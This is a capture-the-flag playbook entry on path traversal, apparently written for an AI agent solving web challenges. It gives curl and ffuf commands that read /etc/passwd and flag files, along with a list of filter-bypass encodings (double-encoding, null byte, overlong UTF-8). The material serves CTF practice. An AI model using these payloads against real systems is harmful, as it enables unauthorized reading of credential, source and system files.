---
id: path-traversal-arbitrary-file-read
category: WEB
tags: [path-traversal, directory-traversal, lfi, arbitrary-file-read, dot-dot-slash, url-encoding, double-encoding, null-byte, absolute-path, download-endpoint, static-file, filter-bypass, ffuf]
tools: [ffuf]
manuals: ["Manuals/ffuf/3. Contexto para Claude.md"]
title: "Path traversal: read an arbitrary file via a path/filename parameter"
difficulty: easy
created: 2026-12-14
updated: 2026-12-14
related: [ssrf-lfi-filter-bypass, xxe-external-entity-file-read, generic-recon-scanner]
---

## How to recognize this pattern

- A parameter names a file the server reads back: `?file=`, `?page=`, `?download=`, `?doc=`,
  `?template=`, `?lang=`, `?path=`, an `Accept-Language`/theme selector, or a path segment like
  `/download/report.pdf`.
- The response returns the file's **content** (not a URL it fetches — that's SSRF, see related). The
  value often ends up in `open()`/`fopen()`/`readFile()`/`sendFile()` concatenated onto a base dir.
- The flag is a fixed local file: `/flag`, `/flag.txt`, `/app/flag`, the app source, `/etc/passwd`
  as a proof-of-read.

This is the **read primitive** only. For turning a constrained include into RCE (session/log
poisoning, `php://filter`) and for SSRF URL-filter bypasses, use `ssrf-lfi-filter-bypass`.

## Method

### 1. Confirm the primitive
```bash
curl -s "$B/?file=/etc/passwd"          # absolute path, if the base dir isn't forced
curl -s "$B/?file=../../../../etc/passwd"   # climb out of the base dir
```
A `root:x:0:0:` line (or the file you aimed at) confirms it. Then point it at the flag:
```bash
curl -s "$B/?file=../../../../flag.txt"
```

### 2. Bypass a naive `../` filter

Servers that strip or block `../` usually forget an equivalent encoding. Try, in order:

- **URL-encode:** `%2e%2e%2f` (`../`), `%2e%2e/`, `..%2f`
- **Double-encode** (server decodes twice): `%252e%252e%252f`
- **Non-recursive strip bypass:** `....//` and `..././` — stripping one `../` leaves a `../`
- **Backslash (Windows/some parsers):** `..\..\..\` and `..%5c`
- **Absolute path** when the base isn't prepended: `/flag.txt`
- **Overlong UTF-8 / unicode:** `%c0%ae%c0%ae/` (old decoders)
- **Null byte** (legacy PHP/Perl, when an extension is appended): `../../flag.txt%00.png`
- **Leading slash tricks against path normalization:** `....//....//flag`

### 3. Fuzz the bypass automatically

Build a wordlist of traversal variants and run `ffuf`, matching on a known string or size change:
```bash
ffuf -u "$B/?file=FUZZ" -w traversals.txt -mr 'root:x:0:0'   # or your flag regex
# traversals.txt: one payload per line targeting /etc/passwd with each encoding above
```

### 4. Discover the flag's real path

If `/flag.txt` 404s, enumerate likely names/locations instead of guessing one:
`/flag`, `/flag.txt`, `flag`, `../flag`, `/app/flag`, `/home/<user>/flag`, the app source
(`app.py`, `index.php`, `config.*`) to read where the flag file is referenced, then read that.

## Gotchas

- Distinguish **read** (traversal/LFI, returns bytes) from **fetch** (SSRF, server makes a request).
  Different payloads, different entry — don't throw `file://` wrappers at a plain `open()` sink.
- If the app appends a fixed extension (`.php`, `.html`), either use the null byte (legacy only) or a
  wrapper that tolerates it; otherwise you can only read files of that extension.
- A traversal that reads source code is often more valuable than reading the flag directly — the
  source reveals the real flag path, secret keys, and other endpoints.
- Match on content (`-mr`), not status code: many apps return 200 with an error body on failure.

## Related / Cross-reference

- `ssrf-lfi-filter-bypass`: escalate this read into RCE (log/session poisoning, `php://filter`) and
  the full SSRF URL-filter bypass list.
- `xxe-external-entity-file-read`: the same file-read primitive via an XML external entity.
- `generic-recon-scanner`: find the parameter/endpoint in the first place.
